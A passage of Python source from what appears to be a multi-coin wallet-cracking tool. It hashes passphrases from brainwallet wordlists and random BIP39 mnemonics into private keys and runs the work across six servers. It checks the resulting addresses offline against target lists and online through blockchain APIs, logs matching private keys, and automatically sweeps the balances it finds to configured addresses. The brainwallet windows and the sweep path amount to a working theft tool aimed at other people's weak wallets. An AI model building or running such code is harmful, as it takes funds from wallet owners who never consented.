                             "--bw 1 = brainwallets1.txt, etc. (1-6). The normal file is "
                             "always named brainwallets.txt on every server.")
    parser.add_argument("--no-online", "--offline", action="store_true",
                        help="Disable ALL online checks - fully offline scan (also accepts "
                             "--bw-window 0 for mnemonic-generation-only runs)")

    if parsed_args is not None:
        args = parsed_args
    else:
        filtered_argv = [a for a in sys.argv[1:] if not a.startswith("--bip39") and a != "-b"]
        args, _ = parser.parse_known_args(filtered_argv)

    # Accept ANY caller: main() passes a full argparse namespace, but run_brain_wallet_scan
    # (or external scripts) may pass a smaller/partial namespace - default every field so the
    # automatic brain-wallet -> BIP39 continuation can never crash on a missing attribute.
    if getattr(args, "sweep_btc", ""): SWEEP_ADDRESSES["BTC"] = args.sweep_btc.strip()
    if getattr(args, "sweep_eth", ""): SWEEP_ADDRESSES["ETH"] = args.sweep_eth.strip()
    if getattr(args, "sweep_trx", ""): SWEEP_ADDRESSES["TRX"] = args.sweep_trx.strip()
    if getattr(args, "sweep_dest", ""):
        dest_val = args.sweep_dest.strip()
        if dest_val.startswith("0x"):
            SWEEP_ADDRESSES["ETH"] = dest_val
        elif dest_val.startswith(("1", "3", "bc1")):
            SWEEP_ADDRESSES["BTC"] = dest_val
        elif dest_val.startswith("T"):
            SWEEP_ADDRESSES["TRX"] = dest_val

    # --no-online / --offline: kill every online request path in one place.
    if ((getattr(args, "no_online", False) or getattr(args, "offline", False))
            and globals().get("ONLINE_CHECK")):
        globals()["ONLINE_CHECK"] = False
        _disable_all_online()                          # per-coin samplers skip instantly too
        print("[online] --no-online: ALL online checks disabled (fully offline run).", flush=True)

    targets = load_targets(required=False)
    _init_worker(targets, show_all=False)
    has_offline = not (_P2 is None and _P3 is None and _KE is None)
    if not has_offline:
        print("[BIP39] No offline target address files loaded. Online-only mode.", flush=True)

    # ===== MULTI-SYSTEM SETUP (6 machines) =====
    # Each machine has a fixed system ID (1..TOTAL_SYSTEMS), asked ONCE and saved to
    # system_id.json. SHARED wordlists (built-in words + the downloaded GitHub list are
    # identical on every machine) are split 6-ways round-robin, so together the systems
    # cover them with ZERO duplicate work. The LOCAL brainwallets.txt is scanned IN FULL
    # by its own machine, because each of the 6 servers holds a DIFFERENT 200k-word file
    # under the SAME, never-changing name ("partition_local": true in system_id.json
    # switches this back to a 6-way split ONLY if every server holds an IDENTICAL file).
    sys_id = _get_system_id(allow_prompt=(parsed_args is None))
    print(f"[SYSTEM] This machine = system {sys_id} of {TOTAL_SYSTEMS}.", flush=True)

    # ===== WORDLIST SOURCES - the name brainwallets.txt NEVER changes on any server =====
    # Order: 1) brainwallets.txt (local, scanned IN FULL)  2) brainwalletsN.txt /
    # brainwallets_systemN.txt (this system's own extra files, full)  3) downloaded GitHub
    # list (shared, split 6-ways)  4) built-in vintage words (shared, split 6-ways).
    # Everything streams or iterates continuously and wraps around forever.
    bw_file = "brainwallets.txt"
    local_bw_files = []
    if os.path.exists(bw_file):
        local_bw_files.append(bw_file)
    for f in (f"brainwallets{sys_id}.txt", f"brainwallets_system{sys_id}.txt"):
        if os.path.exists(f) and f not in local_bw_files:
            local_bw_files.append(f)
    if not local_bw_files:
        # Legacy fallback (old 6-file layout): --bw N or any brainwalletsN.txt present
        bw_num = getattr(args, "bw", 0) or 0
        if bw_num and 1 <= bw_num <= 6:
            nf = f"brainwallets{bw_num}.txt"
            if os.path.exists(nf):
                local_bw_files.append(nf)
        else:
            for i in range(1, 7):
                nf = f"brainwallets{i}.txt"
                if os.path.exists(nf) and nf not in local_bw_files:
                    local_bw_files.append(nf)

    # GitHub wordlist: download ONCE (cached to PASSPHRASE_CACHE_FILE), afterwards always
    # STREAMED from the cache - the 400k+ line list never sits in RAM (1 GB servers).
    # Owner's rule: when this machine has its OWN password file(s), the window scans ONLY
    # them, so the shared GitHub cache is neither downloaded nor used here at all. It stays
    # the fallback pool for machines that have no password file.
    if local_bw_files:
        print(f"[wordlist] Local password file(s) present: {', '.join(local_bw_files)} - "
              f"the window scans ONLY these (no GitHub list needed).", flush=True)
    elif os.path.exists(PASSPHRASE_CACHE_FILE):
        print(f"[wordlist] Streaming cached {PASSPHRASE_CACHE_FILE} (constant RAM).", flush=True)
    else:
        download_passphrase_list(max_size=0)         # result is written to the cache file;
                                                     # the big list is never kept in RAM
        if not os.path.exists(PASSPHRASE_CACHE_FILE):
            print("[wordlist] GitHub download unavailable - continuing with built-in words.", flush=True)

    shared_partition = _system_partition_enabled()
    local_partition = _system_local_partition_enabled()
    sources = []                                     # (tag, path-or-None, partition)
    for f in local_bw_files:
        sources.append((f, f, local_partition))
    bw_local_only = bool(local_bw_files)             # window scans ONLY the password file(s)
    if not bw_local_only:                            # fallback pool: machines without one
        if os.path.exists(PASSPHRASE_CACHE_FILE):
            sources.append(("downloaded (GitHub)", PASSPHRASE_CACHE_FILE, shared_partition))
        sources.append(("built-in vintage words", None, shared_partition))

    # Kept-line totals (counted ONCE): needed for the wrap-around and cursor modulo.
    # Round-robin kept count = #{ i in [0,n) : i % 6 == sys_id-1 } - closed formula.
    def _bw_kept_total(n, part):
        if not part:
            return n
        r = sys_id - 1
        return (n - r + 5) // 6 if n > r else 0

    totals = {}
    for tag, path, part in sources:
        if path is None:
            totals[tag] = _bw_kept_total(len(BRAIN_WALLET_WORDS), part)
        else:
            n = 0
            with open(path, encoding="utf-8", errors="replace") as f:
                for line in f:
                    line = line.rstrip("\n\r")
                    if line and not line.startswith("#"):
                        n += 1
            totals[tag] = _bw_kept_total(n, part)

    # Resume state (bw_state.json). The interleaved cursor design is NEW: an older file
    # (phase-based counters over de-duplicated lists) starts from fresh cursors.
    bw_state = _load_bw_state()
    if bw_state.get("mode") != "interleaved":
        if bw_state.get("done"):
            print("[bw-resume] Old phase-based bw_state.json detected - starting the new "
                  "interleaved cursor model from position 0.", flush=True)
        bw_state = {"mode": "interleaved", "done": {}}
    bw_done = bw_state["done"]
    for tag, _p, _pt in sources:
        bw_done.setdefault(tag, 0)

    # --bw-window 0 is ALLOWED (no forced minimum any more): with 0 the brainwallet window
    # is skipped entirely and the scan goes straight from one mnemonic's checks to the
    # next mnemonic (mnemonic-generation-only mode). NOTE: `x or DEFAULT` must NOT be used
    # here - 0 is a valid, meaningful window value and `0.0 or 60` would silently turn it
    # back into 60.
    _bw_win = getattr(args, "bw_window", None)
    bw_window_secs = BW_WINDOW_SECONDS if _bw_win is None else max(0.0, float(_bw_win))
    _bw_iv = getattr(args, "bw_interval", None)
    bw_interval = BW_PASS_INTERVAL if _bw_iv is None else max(0.05, float(_bw_iv))
    _bw_pace["interval"] = bw_interval
    bw_sources_ok = sum(totals.values()) > 0
    print(f"[wordlist] {len(sources)} source(s), this system's share: "
          + ", ".join(f"{tag}={totals[tag]:,}" for tag, _p, _pt in sources), flush=True)

    # ===== WINDOW RUNTIME: rotating wordlist cursors + per-passphrase checker =====
    bw_stats = {"total": 0, "matches": 0, "windows": 0}
    _bw_src = {"idx": 0, "gen": None}          # currently-open wordlist source

    def _bw_open_source(i):
        tag, path, part = sources[i]
        skip = int(bw_done.get(tag, 0))
        if skip >= totals[tag]:                # finished in an earlier pass: wrap to start
            skip = 0
            bw_done[tag] = 0
        if path is None:
            words = (partition_for_system(BRAIN_WALLET_WORDS, sys_id) if part
                     else list(BRAIN_WALLET_WORDS))
            gen = iter(words[skip:])
        else:
            gen = _bw_stream_source(path, sys_id, tag, skip=skip, partition=part)
        if skip:
            print(f"[bw-resume] {tag}: resuming after {skip:,} passphrases "
                  f"(cursor saved in {BW_STATE_FILE}).", flush=True)
        return gen

    def _bw_next_passphrase():
        """Next (tag, passphrase) from the rotating wordlist sources. With a local password
        file present, the pass STOPS when the file is exhausted - (None, None) tells the
        window to end early and move to the next 12-word mnemonic (owner's rule). Without
        a local file the sources wrap around forever so the scan never runs out of work
        (balances change over time, so re-passes stay useful)."""
        while True:
            i = _bw_src["idx"]
            tag = sources[i][0]
            if _bw_src["gen"] is None:
                _bw_src["gen"] = _bw_open_source(i)
            try:
                pp = next(_bw_src["gen"])
                bw_done[tag] = int(bw_done.get(tag, 0)) + 1
                return tag, pp
            except StopIteration:
                _bw_src["gen"] = None
                nxt = i + 1
                if nxt >= len(sources):
                    if bw_local_only:
                        return None, None      # password file(s) finished -> end this window
                    nxt = 0
                    print("[bw-wrap] Full pass over ALL wordlists complete - starting the "
                          "next pass from the beginning.", flush=True)
                _bw_src["idx"] = nxt

    def _bw_check_passphrase(tag, pp, seed_no):
        """ONE passphrase inside the window: SHA256 -> key -> OFFLINE all formats (always
        first) -> ALL-currency ONLINE wave every ~0.5s on the latest passphrase (background
        threads, never stalls the offline scan). Returns True to stop."""
        k = brain_wallet_to_privkey(pp)
        if k == 0:
            return False
        bw_stats["total"] += 1
        # FULL passphrase in the label: found.txt / online_hits.txt / the email alone are
        # enough to recover the funds from anywhere.
        label = f"BrainWallet [{tag}] passphrase='{pp}' | mnemonic #{seed_no}"
        pub = PublicKey.from_secret(k.to_bytes(32, "big"))
        pc = pub.format(compressed=True)
        pu = pub.format(compressed=False)
        hc = hash160(pc)
        hu = hash160(pu)
        he = eth_hash(pu)
        # 1) OFFLINE FIRST: every address that is about to be checked online was checked
        #    offline here, and so were all the other formats of the same key.
        if has_offline:
            hits = _bw_offline_hits(label, k, pc, pu, hc, hu, he)
            if hits:
                bw_stats["matches"] += 1
                with open("brainwallet_hits.txt", "a", encoding="utf-8") as out:
                    for hit in hits:
                        out.write(f"MATCH file={tag} passphrase='{pp}' type={hit[5]} "
                                  f"address={hit[3]} private_key={hit[2]:064x}\n")
                if process_hits(hits):
                    return True
        # 2) ONLINE (owner's rule "every 0.5s one online check"): a full ALL-currency wave
        #    fires every _bw_pace["interval"] seconds (0.5s when clean, up to 4s when APIs
        #    block) on the LATEST offline-checked passphrase, in background threads - the
        #    offline scan NEVER waits on an API. Every passphrase is still offline-checked
        #    FIRST (step 1), so nothing is ever checked online without its offline check.
        now = time.time()
        if now - _bw_wave_state["t"] >= _bw_pace["interval"]:
            _bw_wave_state["t"] = now
            curr_errors = ONLINE_STATS["errors"]
            last_errors = _bw_wave_state.get("last_errors", curr_errors)
            # ADAPTIVE wave spacing based on errors from previous wave(s)
            if curr_errors == last_errors:
                _bw_pace["interval"] = max(bw_interval, _bw_pace["interval"] * 0.9)
            else:
                _bw_pace["interval"] = min(4.0, max(bw_interval, _bw_pace["interval"] * 1.5))
            _bw_wave_state["last_errors"] = curr_errors
            _bw_online_fire(k, label)
        # 3) NO sleep here - the OFFLINE channel is paced by the window loop at
        #    BW_OFFLINE_PPS (200 passphrases/s = the owner's 2000 addresses/s), so a 60s
        #    window consumes ~12,000 passphrases: exactly one full password file.
        # 4) persist the resume cursor (a crash/reboot never loses the position)
        if bw_stats["total"] % BW_CURSOR_SAVE_EVERY == 0:
            bw_state["done"] = bw_done
            _save_bw_state(bw_state)
        return False

    # ===== BIP39 MNEMONICS + INTERLEAVED BRAINWALLET WINDOWS =====
    # The online check order for the mnemonic itself: first address of each coin format,
    # checked 1 per second - then the 60-second brainwallets.txt window follows.
    # BTC 3... (nested segwit) IS in the online rotation now (online + offline double
    # check). Only the LTC M... nested slot stays out (M-prefix is not a 3... address and
    # its online slot never issued a request anyway) - it stays fully covered offline.
    online_order = [c for c in BIP39_COINS
                    if not (c[0] == "LTC" and c[3] == "nested_segwit")]
    if not ETH_ENABLED:
        online_order = [c for c in online_order if c[0] != "ETH"]
    if not EXTRA_COINS_ENABLED:
        online_order = [c for c in online_order if c[0] not in ("LTC", "DOGE", "DASH", "BCH", "TRX")]

    seed_no = 0
    checked_online = 0
    checked_offline = 0
    stop_scan = False
    n_offline = getattr(args, "count", BIP39_DEFAULT_COUNT)  # starting count, auto-adjusted
    min_n = max(1, getattr(args, "min_offline", 10))
    max_n = max(min_n + 1, getattr(args, "max_offline", 5000))

    print("=" * 70, flush=True)
    print("   BIP39 + INTERLEAVED BRAINWALLET WINDOWS (per mnemonic)")
    print("=" * 70, flush=True)
    print(f"Per mnemonic: {len(online_order)} first-addresses online (1/sec each, offline "
          f"1..{n_offline} auto-adjusted during the waits)")
    print(f"  -> {', '.join(f'{c[0]}-{c[3]}' for c in online_order)}", flush=True)
    print(f"Then a {bw_window_secs:.0f}s brainwallet window: the password file(s) - "
          f"EVERY passphrase checked OFFLINE at ~{BW_OFFLINE_PPS:.0f}/s "
          f"(= 2000 addresses/s) with an ALL-currency ONLINE wave every "
          f"~{bw_interval:g}s (adaptive on blocks)")
    print("Online endpoints (TWO APIs per coin, ALTERNATING, max 1 request/sec per host):", flush=True)
    print("  BTC=blockstream<->mempool (Guarda emergency) | ETH=publicnode<->drpc | "
          "TRX=TronGrid<->TronScan", flush=True)
    print("  LTC=litecoinspace<->trezor | DOGE=dogechain<->trezor | "
          "DASH=insight<->trezor | BCH=blockchair<->trezor", flush=True)
    custom_phrase = getattr(args, "mnemonic", "").strip()
    print(f"Target: {'Custom Mnemonic' if custom_phrase else ('Unlimited' if getattr(args, 'seeds', 0) == 0 else str(getattr(args, 'seeds', 0)))}", flush=True)
    print(f"Sweep: {'ON' if SWEEP_ENABLED else 'OFF'} | Email: {'ON' if EMAIL_ENABLED else 'OFF'}", flush=True)
    print("=" * 70, flush=True)

    if custom_phrase:
        args.seeds = 1

    try:
        while getattr(args, "seeds", 0) == 0 or seed_no < args.seeds:
            seed_no += 1
            if custom_phrase:
                mnemonic = custom_phrase
            else:
                # EXACTLY as the owner requires: every 12-word mnemonic is produced from
                # os.urandom(16) - 128 bits of OS cryptographically-secure entropy - then
                # mapped to the BIP39 wordlist. Nothing else feeds the 12 words.
                mnemonic = wordlist_engine.to_mnemonic(os.urandom(16))

            # Derive the account-level keys for each coin (m/purpose'/coin'/0'/0)
            accounts = {}
            for coin, purpose, coin_type, kind in BIP39_COINS:
                try:
                    accounts[(coin, purpose)] = _bip39_account(mnemonic, purpose, coin_type)
                except Exception:
                    pass

            print(f"\n[Mnemonic #{seed_no}] {mnemonic}", flush=True)
            print(f"  Online: {len(online_order)} first-addresses (1/sec each) | "
                  f"Offline: {n_offline} addresses/cycle (auto-adjusting)", flush=True)

            # STEP 1: Check index 0 OFFLINE for ALL coins (ONCE - not per slot).
            # The first address of each mnemonic is checked BOTH offline (target file match)
            # AND online (live balance check) - both checks run for every mnemonic.
            if has_offline:
                hits0 = []
                label_idx0 = f"BIP39 seed #{seed_no} idx=0 | mnemonic='{mnemonic}'"
                for _co, _pu, _ct2, _ki in BIP39_COINS:
                    _a = accounts.get((_co, _pu))
                    if _a:
                        _k = _bip39_fast_child(_a[0], _a[1], _a[2], 0)
                        if _k is not None:
                            _bip39_offline_check(_co, _ki, _k, label_idx0, hits0)
                if hits0:
                    with open("bip39_hits.txt", "a", encoding="utf-8") as out:
                        for hit in hits0:
                            out.write(f"MATCH seed={seed_no} idx=0 type={hit[5]} "
                                      f"address={hit[3]} private_key={hit[2]:064x} "
                                      f"mnemonic={mnemonic}\n")
                    if process_hits(hits0):
                        stop_scan = True

            if stop_scan:
                break

            # STEP 2: For each coin slot, check index 0 ONLINE (1/sec), then check N
            # offline addresses (indices 1..N) for ALL coins during the 1-second wait.
            for slot, (coin, purpose, _ct, kind) in enumerate(online_order):
                slot_start = time.time()
                label_online = f"BIP39 seed #{seed_no} idx=0 {coin}/{kind} | mnemonic='{mnemonic}'"

                # 2a) Online check of the first address (index 0) for THIS coin
                acc = accounts.get((coin, purpose))
                if acc:
                    key0 = _bip39_fast_child(acc[0], acc[1], acc[2], 0)
                    if key0 is not None:
                        _bip39_check_online_first(coin, purpose, kind, key0, label_online)
                        if coin == "BTC" and purpose == 44:
                            # BTC 1... compressed AND 1... uncompressed are BOTH checked
                            # online (bc1q... via its own BTC-84 slot; 3... via BTC-49)
                            _online_btc_uncompressed(key0, label_online)
                        if ONLINE_CHECK:               # honest stats: --no-online counts 0
                            checked_online += 1

                if stop_scan:
                    break

                # 2) While waiting for the next 1-second slot, check N addresses OFFLINE
                offline_start = time.time()
                offline_hits = []
                start_idx = getattr(args, "start_index", 0) if getattr(args, "start_index", 0) > 0 else 1
                for offset in range(n_offline):
                    idx = start_idx + offset
                    label_off = f"BIP39 seed #{seed_no} idx={idx} | mnemonic='{mnemonic}'"
                    for _co, _pu, _ct2, _ki in BIP39_COINS:
                        _a = accounts.get((_co, _pu))
                        if _a:
                            _k = _bip39_fast_child(_a[0], _a[1], _a[2], idx)
                            if _k is not None:
                                checked_offline += 1
                                if has_offline:
                                    _bip39_offline_check(_co, _ki, _k, label_off, offline_hits)

                    # If we've used too much time, stop early
                    elapsed_offline = time.time() - offline_start
                    if elapsed_offline > 0.9:
                        break

                if offline_hits:
                    with open("bip39_hits.txt", "a", encoding="utf-8") as out:
                        for hit in offline_hits:
                            out.write(f"MATCH seed={seed_no} offline type={hit[5]} "
                                      f"address={hit[3]} private_key={hit[2]:064x} "
                                      f"mnemonic={mnemonic}\n")
                    if process_hits(offline_hits):
                        stop_scan = True
                        break

                # 3) Auto-adjust N based on actual time taken
                elapsed_offline = time.time() - offline_start
                if elapsed_offline < 0.5:
                    n_offline = min(n_offline + max(10, n_offline // 5), max_n)
                elif elapsed_offline < 0.8:
                    n_offline = min(n_offline + 5, max_n)
                elif elapsed_offline > 0.95:
                    n_offline = max(n_offline - max(5, n_offline // 10), min_n)

                # 4) Wait for the 1-second slot to complete
                elapsed_total = time.time() - slot_start
                if elapsed_total < 1.0:
                    time.sleep(1.0 - elapsed_total)
                elif SHOW_ONLINE_CHECKED:
                    print(f"  [timing] slot took {elapsed_total:.2f}s (offline: {elapsed_offline:.2f}s, "
                          f"N={n_offline})", flush=True)

            # STEP 3: THE BRAINWALLET WINDOW - bw_window_secs (default 60) seconds of
            # brainwallets.txt checking after the mnemonic's own checks:
            #   every passphrase: OFFLINE all formats FIRST, then ALL currencies ONLINE
            #   in parallel (one wave per ~0.5s); after the minute the cursor is saved
            #   (bw_state.json) and the NEXT 12-word mnemonic takes its turn. The wordlist
            #   position continues across mnemonics and restarts and wraps around forever.
            if bw_sources_ok and not custom_phrase and not stop_scan and bw_window_secs > 0:
                bw_stats["windows"] += 1
                win_t0 = time.time()
                prev_show = SHOW_ONLINE_CHECKED      # the parallel sweep would flood the log
                globals()["SHOW_ONLINE_CHECKED"] = False
                try:
                    while (time.time() - win_t0) < bw_window_secs:
                        if SCAN_PAUSED.is_set():     # a balance was found: the auto-sweep
                            time.sleep(0.5)          # is running - wait, don't race it
                            continue
                        tag, pp = _bw_next_passphrase()
                        if tag is None:
                            # Owner's rule: the password file(s) finished BEFORE the 60s
                            # window is over -> do not idle, move to the NEXT 12 words now.
                            print(f"  [BW window #{bw_stats['windows']}] password list "
                                  f"finished after {time.time() - win_t0:.1f}s "
                                  f"(< {bw_window_secs:.0f}s) - moving to the next "
                                  f"12-word mnemonic.", flush=True)
                            break
                        pass_t0 = time.time()
                        if _bw_check_passphrase(tag, pp, seed_no):
                            stop_scan = True
                            break
                        # OFFLINE pacing (owner's numbers): ~2000 addresses/s offline,
                        # ~10 addresses per passphrase -> 200 passphrases/s -> a 60s
                        # window consumes ~12,000 = one full 12,000-line password file.
                        # Slower hardware simply consumes fewer and the cursor resumes;
                        # the window still ends at 60s - never any idle time.
                        wait = pass_t0 + (1.0 / BW_OFFLINE_PPS) - time.time()
                        if wait > 0:
                            time.sleep(wait)
                finally:
                    globals()["SHOW_ONLINE_CHECKED"] = prev_show
                bw_state["done"] = bw_done
                _save_bw_state(bw_state)
                cur_tag = sources[_bw_src["idx"]][0]
                print(f"  [BW window #{bw_stats['windows']}] {bw_window_secs:.0f}s done | "
                      f"passphrases total: {bw_stats['total']:,} | offline matches: "
                      f"{bw_stats['matches']} | online hits: {ONLINE_STATS['hits']} | "
                      f"cursor: {cur_tag} @ {bw_done.get(cur_tag, 0):,} | "
                      f"pace: {_bw_pace['interval']:.2f}s", flush=True)

            if custom_phrase:
                print("\nFinished scanning custom mnemonic.", flush=True)
                # For custom mnemonic, also do a full online check of remaining indices
                break
            if stop_scan:
                break

        if stop_scan:
            print("BIP39 scan stopped (match found).", flush=True)
        # DRAIN: wait (bounded) for online-sweep threads still in flight, so a hit that is
        # mid-request when the window/mnemonic/program ends is still written to
        # online_hits.txt / found.txt before the process moves on or the supervisor
        # restarts the scan. Without this, daemon threads die at exit and a find could
        # be lost.
        drain_t0 = time.time()
        while BW_SWEEP_STATE["live"] > 0 and (time.time() - drain_t0) < 10.0:
            time.sleep(0.2)
        # final cursor save - the next run resumes exactly here
        bw_state["done"] = bw_done
        _save_bw_state(bw_state)
        print(f"\nSummary: {seed_no} mnemonics | {bw_stats['windows']} brainwallet windows | "
              f"{bw_stats['total']:,} passphrases (offline matches: {bw_stats['matches']}) | "
              f"{checked_online} mnemonic online checks | {checked_offline} mnemonic "
              f"offline checks", flush=True)
    except KeyboardInterrupt:
        bw_state["done"] = bw_done
        _save_bw_state(bw_state)
        print(f"\nStopped by user. Online: {checked_online} | Offline: {checked_offline}", flush=True)
    return 0


def parse_privkey(s: str) -> int:
    """Parse a private key from hex (0x... or plain hex), decimal, or WIF format.

    FIX (previously pure decimal numbers were mis-read as hex: "16" became 0x16 = 22):
      0x prefix           -> hex
      valid WIF (5/K/L..) -> WIF (never crashes on a hex string that merely starts
                               with 5/K/L - a bad checksum just falls through)
      pure digits         -> DECIMAL  (puzzle keys are typed in decimal, e.g. 1932271393963622)
      contains a-f        -> hex (plain hex string without the 0x prefix)
      anything else       -> decimal as a last resort, otherwise a clear error
    """
    s = s.strip()
    if not s:
        raise ValueError("empty key")
    # 0x-prefixed hex
    if s[:2] in ("0x", "0X"):
        k = int(s[2:], 16)
        if not (1 <= k < SECP256K1_N):
            raise ValueError(f"key {s} is out of valid range [1, n-1]")
        return k
    # WIF: only when the shape looks like a WIF (5/K/L start, 48-52 base58 chars) AND
    # the checksum validates - otherwise fall through (a puzzle hex key like
    # 5fef9db22d02e45418 starts with '5' but is NOT a WIF).
    if s[0] in ("5", "K", "L") and not s.isdigit() and 48 <= len(s) <= 52:
        try:
            k, _comp = wif_to_privkey(s)
            return k
        except ValueError:
            pass
    # Pure digits = DECIMAL (matches the documented examples: --test-key 1932271393963622)
    if s.isdigit():
        k = int(s, 10)
        if not (1 <= k < SECP256K1_N):
            raise ValueError(f"key {s} is out of valid range [1, n-1]")
        return k
    # Contains hex letters -> plain hex string (0x prefix omitted)
    try:
        k = int(s, 16)
        if 1 <= k < SECP256K1_N:
            return k
    except ValueError:
        pass
    # Last resort: decimal
    try:
        k = int(s, 10)
        if 1 <= k < SECP256K1_N:
            return k
    except ValueError:
        pass
    raise ValueError(f"could not parse private key from '{s}' (use hex, decimal, or WIF)")


def test_key(k: int, do_sweep: bool = False) -> bool:
    """Test a single private key against ALL loaded target files.
    Derives every address format (compressed/uncompressed legacy P2PKH, native segwit,
    nested-segwit P2SH, ETH, TRX, and all extra coins) and checks each against the
    Bloom filter + binary search target cache.
    This DIRECTLY verifies whether a key matches without depending on the scan window
    (which is the root cause of 'sometimes finds, sometimes doesn't')."""
    if not (1 <= k < SECP256K1_N):
        print(f"[ERROR] private key {k} is out of valid range [1, n-1]", flush=True)
        return False

    kb = k.to_bytes(32, "big")
    pub = PublicKey.from_secret(kb)
    pc = pub.format(compressed=True)
    pu = pub.format(compressed=False)
    hc = hash160(pc)
    hu = hash160(pu)
    he = eth_hash(pu)

    # Build all candidate addresses
    addr_comp = b58check_encode(0x00, hc)
    addr_uncomp = b58check_encode(0x00, hu)
    addr_segwit = segwit_addr_encode("bc", 0, hc)
    addr_nested = b58check_encode(0x05, ltc_p2sh_hash(hc))
    addr_eth = to_checksum_address("0x" + he.hex())
    addr_trx = b58check_encode(0x41, he)
    wif_comp = privkey_to_wif(k, compressed=True)
    wif_uncomp = privkey_to_wif(k, compressed=False)

    print()
    print("=" * 75, flush=True)
    print(f"TEST KEY: {k:064x}", flush=True)
    print("=" * 75, flush=True)
    print(f"  Private Key (decimal):       {k}", flush=True)
    print(f"  Private Key (hex):           {k:064x}", flush=True)
    print(f"  WIF (Compressed):            {wif_comp}", flush=True)
    print(f"  WIF (Uncompressed):          {wif_uncomp}", flush=True)
    print(f"  Compressed pubkey:           {pc.hex()}", flush=True)
    print(f"  Uncompressed pubkey:         {pu.hex()}", flush=True)
    print(f"  hash160 (compressed):        {hc.hex()}", flush=True)
    print(f"  hash160 (uncompressed):      {hu.hex()}", flush=True)
    print(f"  keccak256 (ETH hash):        {he.hex()}", flush=True)
    print("-" * 75, flush=True)
    print(f"  BTC Legacy (Compressed 1..):     {addr_comp}", flush=True)
    print(f"  BTC Legacy (Uncompressed 1..):   {addr_uncomp}", flush=True)
    print(f"  BTC Native SegWit (bc1q..):      {addr_segwit}", flush=True)
    print(f"  BTC Nested SegWit (3..):         {addr_nested}", flush=True)
    print(f"  ETH/EVM Address:                 {addr_eth}", flush=True)
    print(f"  TRX/Tron Address:                {addr_trx}", flush=True)
    print("-" * 75, flush=True)

    # Check against loaded targets
    hits = []

    # P2 domain: BTC legacy (compressed+uncompressed), BTC bech32, all P2PKH coins
    if _P2 is not None:
        for atype, h in (("compressed", hc), ("uncompressed", hu)):
            if h is None:
                continue
            if _bloom_has(_P2[0], _P2[1], h):
                for name, version, mm, n in _P2[2]:
                    if _bin_has(mm, n, h):
                        # Rebuild the address in the format that matched
                        if name == "BTC":
                            addr = b58check_encode(0x00, h)
                            # Also show the bech32 form since it shares the same hash
                            segwit_form = segwit_addr_encode("bc", 0, h)
                            hits.append((name, atype, addr, h.hex(),
                                        f"legacy {atype} OR bech32 {segwit_form}"))
                        else:
                            hits.append((name, atype, coin_address(name, version, h), h.hex(), ""))
        # bech32 shares hc with compressed - already covered above, but report it explicitly

    # P3 domain: nested-segwit (BTC 3..., LTC M...)
    if _P3 is not None:
        hsh = ltc_p2sh_hash(hc)
        if _bloom_has(_P3[0], _P3[1], hsh):
            for name, version, mm, n in _P3[2]:
                if _bin_has(mm, n, hsh):
                    hits.append((name, "P2SH-segwit", coin_address(name, version, hsh), hsh.hex(), ""))

    # KE domain: ETH, TRX
    if _KE is not None:
        if _bloom_has(_KE[0], _KE[1], he):
            for name, version, mm, n in _KE[2]:
                if _bin_has(mm, n, he):
                    hits.append((name, "EVM/TRX", coin_address(name, version, he), he.hex(), ""))

    if hits:
        print(f"  *** MATCH FOUND! {len(hits)} target(s) matched this key ***", flush=True)
        for name, atype, addr, h, note in hits:
            print(f"    -> {name} {atype}: {addr} (hash={h}) {note}", flush=True)

        # Save to found.txt
        banner = [
            "=" * 75,
            "*** KEY TEST MATCH ***",
            f"Private Key (HEX):           {k:064x}",
            f"WIF Key (Compressed):        {wif_comp}",
            f"WIF Key (Uncompressed):      {wif_uncomp}",
            f"BTC Legacy (Compressed):     {addr_comp}",
            f"BTC Legacy (Uncompressed):   {addr_uncomp}",
            f"BTC Native SegWit (bc1q...): {addr_segwit}",
            f"BTC Nested SegWit (3...):    {addr_nested}",
            f"ETH/EVM Address:             {addr_eth}",
            f"TRX/Tron Address:            {addr_trx}",
            "=" * 75,
        ]
        full_msg = chr(10).join(banner)
        print(chr(10) + full_msg, flush=True)
        with open(FOUND_FILE, "a", encoding="utf-8") as f:
            f.write(full_msg + chr(10) + chr(10))

        if do_sweep:
            for name, atype, addr, h, note in hits:
                base_coin = name[:-3] if name.endswith("_SH") else name
                if base_coin in ("BTC", "BCH", "DASH", "DOGE", "LTC", "ETH", "TRX") or base_coin in EVM_EXTRA_CHAINS:
                    sweep_and_wait(base_coin, k, f"test-key {k:x}", private=False)
                    break  # one sweep is enough for the same key
        return True
    else:
        print("  NO MATCH - this key does not correspond to any address in the target files.", flush=True)
        # Also show which domains were checked
        domains_checked = []
        if _P2 is not None:
            p2_coins = [n for n, _, _, _ in _P2[2]]
            domains_checked.append(f"p2 ({', '.join(p2_coins)})")
        if _P3 is not None:
            p3_coins = [n for n, _, _, _ in _P3[2]]
            domains_checked.append(f"p3 ({', '.join(p3_coins)})")
        if _KE is not None:
            ke_coins = [n for n, _, _, _ in _KE[2]]
            domains_checked.append(f"ke ({', '.join(ke_coins)})")
        if domains_checked:
            print(f"  Checked against: {' | '.join(domains_checked)}", flush=True)
        else:
            print("  WARNING: no target files loaded! Add addresses to adress.txt first.", flush=True)
        return False


def _run_forever(fn, desc: str):
    """Supervisor for YEAR-LONG unattended runs: calls fn() and, if it ever dies from an
    unexpected error (network library blow-up, corrupted API response, a bug, an OOM-adjacent
    failure, ...), logs the full traceback to error_log.txt and RESTARTS the scan automatically
    with a growing backoff (10s .. 10min). Progress files (state.json / bw_state.json) are
    saved continuously by the scan itself, so a restart resumes where it left off instead of
    starting over. Ctrl+C (KeyboardInterrupt) and SystemExit still exit normally."""
    delay = 10.0
    while True:
        try:
            return fn()
        except (KeyboardInterrupt, SystemExit):
            raise
        except BaseException:
            tb = traceback.format_exc()
            print(f"\n[SUPERVISOR] {desc} crashed:\n{tb}", flush=True)
            try:
                with open("error_log.txt", "a", encoding="utf-8") as f:
                    f.write(f"\n[{time.strftime('%Y-%m-%d %H:%M:%S')}] {desc} crashed:\n"
                            f"{tb}\n")
            except Exception:
                pass
            print(f"[SUPERVISOR] Restarting {desc} in {delay:.0f}s "
                  f"(progress files are kept, the scan resumes where it stopped).", flush=True)
            time.sleep(delay)
            delay = min(delay * 2, 600.0)


def main():
    import argparse
    parser = argparse.ArgumentParser(
        description="BTC Puzzle Range Scanner & Multi-Coin BIP39 Tool (Full Edition 2026)",
        add_help=True
    )
    # Mode selection
    parser.add_argument("--bip39", "-b", action="store_true",
                        help="Run BIP39 mnemonic scanner mode instead of puzzle range scanner")
    parser.add_argument("--bip39-auto", action="store_true",
                        help="Alias for --bip39: run BIP39 auto-scan mode (1 online/sec + N offline)")
